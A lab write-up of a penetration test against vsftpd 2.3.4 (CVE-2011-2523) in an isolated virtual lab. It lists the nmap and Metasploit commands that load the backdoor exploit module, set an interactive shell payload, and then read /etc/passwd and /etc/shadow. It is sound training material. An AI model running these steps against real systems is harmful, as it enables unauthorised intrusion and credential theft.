Commands & Technical Documentation

This document presents the main commands used during the manual penetration testing of the vsftpd 2.3.4 service, organized according to the testing methodology.

Target IP: "192.xxx.xxx.xxx"

«Replace the redacted IP address with the actual laboratory target IP when reproducing the commands in your authorized environment.»

---

1. Reconnaissance

1.1 Network Connectivity Test

ping -c 4 <TARGET_IP>

Purpose: Verify network connectivity between the attacking machine and the target.

1.2 FTP Service Detection

nmap -sV -p 21 <TARGET_IP>

Purpose: Scan TCP port 21 and identify the FTP service and its version.

Expected Finding: vsftpd 2.3.4.

---

2. Metasploit Configuration

2.1 Launch Metasploit Framework

msfconsole

Purpose: Start the Metasploit interactive console.

2.2 Search for the Vulnerable Service

search vsftpd

Purpose: Search the Metasploit module database for relevant vsftpd modules.

2.3 Load the Exploitation Module

use exploit/unix/ftp/vsftpd_234_backdoor

Purpose: Select the module associated with the vsftpd 2.3.4 backdoor vulnerability.

2.4 Display Module Options

show options

Purpose: Display the required configuration parameters.

2.5 Configure the Target

set RHOST <TARGET_IP>

Purpose: Specify the target machine's IP address.

2.6 Configure the Payload

set PAYLOAD cmd/unix/interact

Purpose: Select the interactive command shell payload.

2.7 Verify Configuration

show options

Purpose: Confirm that the target address and payload are correctly configured.

---

3. Exploitation

3.1 Execute the Exploit

exploit

Purpose: Execute the selected module against the configured laboratory target.

Expected Result: An interactive shell session is established if exploitation succeeds.

---

4. Post-Exploitation

4.1 System Identification

whoami
id
pwd
ls

Purpose:

- "whoami": Identify the current user.
- "id": Display the user's UID, GID and group memberships.
- "pwd": Display the current working directory.
- "ls": List files and directories.

4.2 System Account Information Assessment

cat /etc/passwd
cat /etc/shadow

Purpose:

- "/etc/passwd": Examine system account information.
- "/etc/shadow": Identify the protected password-hash storage file and assess its exposure.

Security Note: Actual password hashes and sensitive account information are intentionally excluded from this documentation.

4.3 Close the Session

exit
exit

Purpose:

- First "exit": Close the interactive target shell.
- Second "exit": Leave the Metasploit console.

---

5. Summary

The assessment covered the following technical stages:

Phase| Main Activities
Reconnaissance| Connectivity testing and service detection
Configuration| Module selection and payload configuration
Exploitation| Controlled vulnerability exploitation
Post-Exploitation| Privilege verification and system assessment
Cleanup| Session termination

---

Project: Manual Penetration Testing of vsftpd 2.3.4

Vulnerability: CVE-2011-2523

Framework: Metasploit Framework

Environment: Isolated Virtual Laboratory
